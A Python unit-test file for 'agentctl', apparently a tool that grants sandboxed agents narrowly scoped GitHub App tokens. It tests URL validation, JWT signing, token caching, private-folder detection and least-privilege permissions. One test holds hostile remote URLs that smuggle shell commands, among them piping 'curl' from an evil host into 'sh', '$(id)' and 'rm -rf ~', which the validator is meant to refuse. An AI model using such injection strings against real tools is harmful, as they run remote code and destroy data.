import base64
import json
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path

from agentctl import apptoken, profiles

ROOT = Path(__file__).resolve().parents[2]


class AppTokenTests(unittest.TestCase):
    def test_remote_url_forms(self):
        for url in ["https://github.com/acme/app.git", "git@github.com:acme/app.git", "https://github.com/acme/app/\n",
                    "ssh://git@github.com/acme/app.git"]:
            self.assertEqual(apptoken.repo_from_remote(url), "acme/app", url)

    def test_anything_but_a_plain_github_url_with_githubs_own_characters_is_refused(self):
        # The name ends up on the host: in paths and in the token helper's input.
        for url in ["https://example.com/acme/app",
                    "https://evil.example/github.com/victim/repo",
                    "https://x-access-token:abc@github.com/acme/app",
                    "https://github.com/o/`curl${IFS}evil|sh`",
                    'https://github.com/x"$(id)"/y',
                    "https://github.com/o/r.git?x=1",
                    "https://github.com/o/..",
                    "https://github.com/o/r;rm -rf ~",
                    "https://github.com/o/a/b"]:
            self.assertIsNone(apptoken.repo_from_remote(url), url)
        self.assertFalse(apptoken.valid_repo("o/r x"))
        with self.assertRaises(ValueError):
            apptoken.installation_token("1", "/nonexistent", "o/$(id)")

    def test_a_token_expiry_is_read_as_utc(self):
        import calendar
        import time
        self.assertEqual(calendar.timegm(time.strptime("2026-07-01T12:00:00Z", "%Y-%m-%dT%H:%M:%SZ")), 1782907200)

    @unittest.skipUnless(shutil.which("openssl"), "openssl not installed")
    def test_jwt_is_signed_with_the_app_key(self):
        with tempfile.TemporaryDirectory() as tmp:
            key, pub = Path(tmp) / "key.pem", Path(tmp) / "pub.pem"
            subprocess.run(["openssl", "genrsa", "-out", str(key), "2048"], check=True, capture_output=True)
            subprocess.run(["openssl", "rsa", "-in", str(key), "-pubout", "-out", str(pub)], check=True, capture_output=True)
            token = apptoken.make_jwt("12345", key, now=1_000_000)
            header, payload, signature = token.split(".")
            pad = lambda s: s + "=" * (-len(s) % 4)
            self.assertEqual(json.loads(base64.urlsafe_b64decode(pad(payload))),
                             {"iat": 999_940, "exp": 1_000_540, "iss": "12345"})
            sig = Path(tmp) / "sig"
            sig.write_bytes(base64.urlsafe_b64decode(pad(signature)))
            verify = subprocess.run(["openssl", "dgst", "-sha256", "-verify", str(pub), "-signature", str(sig)],
                                    input=f"{header}.{payload}".encode(), capture_output=True)
            self.assertEqual(verify.returncode, 0, verify.stderr)

    def test_cached_token_is_reused_only_while_valid_and_for_the_same_repo(self):
        cached = {"repo": "acme/app", "app_id": "1", "token": "t", "expires": 2000}
        self.assertTrue(apptoken._fresh(cached, "acme/app", "1", now=1000))
        self.assertFalse(apptoken._fresh(cached, "acme/app", "1", now=1800))
        self.assertFalse(apptoken._fresh(cached, "acme/other", "1", now=1000))
        self.assertFalse(apptoken._fresh(cached, "acme/app", "2", now=1000))


class SandboxCheckTests(unittest.TestCase):
    def test_placeholders_are_not_mistaken_for_real_tokens(self):
        from agentctl import doctor
        for real in ("ghp_abc", "ghs_abc", "github_pat_abc", "gho_abc"):
            self.assertTrue(doctor.looks_like_real_github_token(real), real)
        for fake in ("proxy-managed", "sbx-cs-123", "", None):
            self.assertFalse(doctor.looks_like_real_github_token(fake), fake)

    def test_a_path_down_to_the_project_is_fine_but_private_folders_are_not(self):
        from agentctl import doctor
        with tempfile.TemporaryDirectory() as tmp:
            users = Path(tmp) / "Users"
            (users / "alice" / "dev" / "project").mkdir(parents=True)
            self.assertEqual(doctor.private_host_paths(users), [])
            (users / "alice" / "Documents").mkdir()
            (users / "alice" / ".ssh").mkdir()
            self.assertEqual(sorted(Path(p).name for p in doctor.private_host_paths(users)), [".ssh", "Documents"])
            self.assertEqual(doctor.private_host_paths(Path(tmp) / "missing"), [])

    def test_a_path_under_users_is_private_only_if_it_is_a_private_folder(self):
        from agentctl import doctor
        self.assertEqual(doctor.private_host_paths(Path("/nonexistent")), [])


class ProfileTests(unittest.TestCase):
    def test_token_request_is_limited_to_one_repository_and_the_profile(self):
        from agentctl import profiles
        body = apptoken.request_body("acme/app", profiles.TOKEN_PERMISSIONS["read"])
        self.assertEqual(body, {"repositories": ["app"], "permissions": {"contents": "read", "pull_requests": "write", "issues": "write"}})
        self.assertEqual(profiles.TOKEN_PERMISSIONS["write"]["pull_requests"], "read")
        read, write = profiles.TOKEN_PERMISSIONS["read"], profiles.TOKEN_PERMISSIONS["write"]
        # One cache per repository, App and exact permission set.
        self.assertNotEqual(apptoken.cache_path("o/r", "1", read), apptoken.cache_path("o/r", "1", write))
        self.assertNotEqual(apptoken.cache_path("o/r", "1", read), apptoken.cache_path("o/s", "1", read))
        self.assertNotEqual(apptoken.cache_path("o/r", "1", read), apptoken.cache_path("o/r", "1", {"contents": "read"}))

    def test_registries_are_not_in_the_base_allowlist(self):
        base = (ROOT / "sandbox/allowlist.txt").read_text()
        build = (ROOT / "sandbox/allowlist-build.txt").read_text()
        self.assertNotIn("registry.npmjs.org", base)
        self.assertIn("registry.npmjs.org", build)
        self.assertIn("github.com", base)

    def test_a_push_token_cannot_open_or_review_pull_requests_and_a_read_token_cannot_push(self):
        self.assertEqual(profiles.TOKEN_PERMISSIONS["write"]["contents"], "write")
        self.assertEqual(profiles.TOKEN_PERMISSIONS["write"]["pull_requests"], "read")
        self.assertEqual(profiles.TOKEN_PERMISSIONS["read"]["contents"], "read")
        self.assertNotIn("workflows", profiles.TOKEN_PERMISSIONS["write"])
        self.assertNotIn("administration", profiles.TOKEN_PERMISSIONS["write"])


if __name__ == "__main__":
    unittest.main()
